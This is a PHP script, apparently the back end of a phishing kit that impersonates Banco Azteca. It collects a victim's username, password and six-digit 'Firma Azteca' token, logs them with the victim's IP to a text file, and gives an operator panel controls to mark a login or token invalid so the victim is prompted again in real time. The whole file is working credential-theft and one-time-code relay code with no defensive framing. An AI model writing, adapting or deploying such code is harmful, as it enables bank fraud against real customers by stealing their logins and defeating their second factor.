<?php
session_start();

// En producción, ocultar errores
// ini_set('display_errors', 1);
// error_reporting(E_ALL);

// --- 1. CAPTURA DE IP REAL (Esencial en Render por el proxy) ---
$ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'IP Desconocida';
if (strpos($ip_cliente, ',') !== false) {
    $ip_parts = explode(',', $ip_cliente);
    $ip_cliente = trim($ip_parts[0]);
}

// --- 2. DEFINICIÓN DE RUTAS ---
$ruta_datos = "/tmp/datos.txt";
$ruta_estado_login = "/tmp/estado_login.txt";
$ruta_estado_token = "/tmp/estado_token.txt";

// Aseguramos que el archivo principal exista
if (!file_exists($ruta_datos)) {
    @file_put_contents($ruta_datos, "");
}

// --- 3. PROCESAMIENTO POR POST (Formulario de Firma Azteca desde acces.php) ---
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // Recibimos el token de 6 dígitos
    if (isset($_POST['token_completo'])) {
        
        // Sanitizamos el token (solo permitimos números)
        $token = preg_replace('/[^0-9]/', '', trim($_POST['token_completo']));
        
        // Recuperamos usuario y clave desde la SESIÓN (los puso guardar_login.php)
        $usuario = $_SESSION['usuario'] ?? 'No capturado';
        $clave   = $_SESSION['clave']   ?? 'No capturada';

        // Construimos el registro final
        $registro = "Fecha: " . date("Y-m-d H:i:s") 
                  . " | IP: " . $ip_cliente 
                  . " | Usuario/Cuenta: " . $usuario 
                  . " | Clave: " . $clave 
                  . " | Firma Azteca / Token: " . $token 
                  . " | Estado: Token Recibido\n";

        // Escribimos de forma segura (LOCK_EX evita corrupción por concurrencia)
        @file_put_contents($ruta_datos, $registro, FILE_APPEND | LOCK_EX);

        // Redirigimos a la pantalla de espera final
        header("Location: espera.php");
        exit();
    }
    
    // Si llega un POST sin token, lo ignoramos y devolvemos al index
    header("Location: index.php");
    exit();
}

// --- 4. CONTROLADORES POR GET (Acciones del Panel de Administración) ---
if (isset($_GET['accion'])) {
    $accion = $_GET['accion'];

    // El admin presionó "Reintentar Usuario" desde el panel
    if ($accion === 'login_invalido') {
        @file_put_contents($ruta_estado_login, "invalido");
        header("Location: panel.php");
        exit();
    }
    
    // El admin presionó "Solicitar Nuevo Token" desde el panel
    if ($accion === 'token_invalido') {
        @file_put_contents($ruta_estado_token, "invalido");
        header("Location: panel.php");
        exit();
    }
}

// Si llega aquí sin POST ni GET válido, redirigimos al index
header("Location: index.php");
exit();
?>
